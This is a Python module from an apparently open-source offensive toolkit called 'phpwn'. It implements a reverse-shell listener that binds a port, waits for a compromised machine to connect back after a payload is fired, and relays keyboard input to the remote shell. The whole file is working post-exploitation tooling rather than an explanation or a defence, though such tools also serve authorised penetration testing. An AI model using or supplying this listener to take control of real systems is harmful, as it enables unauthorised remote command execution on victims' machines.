# -*- coding: utf-8 -*-
#
# phpwn — reverse shell listener, stdlib only
# © 2026 notnomoro — MIT — https://github.com/notnomoro/phpwn
#
"""A small reverse-shell listener, stdlib only.

`revshell` binds one of these before firing the payload; `listen` is the
standalone netcat-style version.  The session loop is deliberately dumb —
raw bytes both ways — because the far end is an unknown ``sh``/``bash``/
PowerShell, not a protocol.
"""

from __future__ import annotations

import socket
import ssl
import sys
import threading
import time
from typing import Optional

from .output import c, icon


class Listener:
    def __init__(self, host: str, port: int):
        self.host = host or "0.0.0.0"
        self.requested_port = port
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.host, port))
        self.sock.listen(1)
        self.sock.settimeout(None)

    @property
    def port(self) -> int:
        return self.sock.getsockname()[1]

    def wait(self, timeout: Optional[float] = None):
        """Accept one connection; (conn, addr) or None on timeout."""
        self.sock.settimeout(timeout)
        try:
            return self.sock.accept()
        except socket.timeout:
            return None
        finally:
            self.sock.settimeout(None)

    def close(self) -> None:
        try:
            self.sock.close()
        except OSError:
            pass

    def __enter__(self) -> "Listener":
        return self

    def __exit__(self, *_exc) -> None:
        self.close()


def interactive(conn: socket.socket, addr, log) -> None:
    """Raw two-way session until the far end closes, or Ctrl-C/Ctrl-D."""
    conn.setblocking(False)
    stop = threading.Event()

    def pump() -> None:
        while not stop.is_set():
            try:
                data = conn.recv(4096)
                if not data:
                    break
                sys.stdout.write(data.decode("utf-8", "replace"))
                sys.stdout.flush()
            except (BlockingIOError, ssl.SSLError):
                time.sleep(0.05)
            except OSError:
                break
        stop.set()

    thread = threading.Thread(target=pump, daemon=True, name="pwn-shell")
    thread.start()
    log.detail("raw session — 'exit' closes it; Ctrl-C returns to phpwn")
    try:
        while not stop.is_set():
            try:
                line = input()
            except EOFError:
                break
            try:
                conn.sendall(line.encode() + b"\n")
            except OSError:
                break
    except KeyboardInterrupt:
        pass
    finally:
        stop.set()
        try:
            conn.close()
        except OSError:
            pass
        thread.join(timeout=2)


def serve(host: str, port: int, log, timeout: Optional[float] = None) -> int:
    """Bind, wait for one connection and drop into the raw session."""
    with Listener(host, port) as listener:
        log.ok(f"{icon('wave')} listening on {listener.host}:{listener.port}"
               " — waiting for the shell")
        accepted = listener.wait(timeout)
        if accepted is None:
            log.error("no connection before the timeout")
            return 1
        conn, addr = accepted
        log.ok(f"{icon('plug')} session from "
               f"{c(addr[0] + ':' + str(addr[1]), 'bold', 'white')}")
        interactive(conn, addr, log)
    return 0
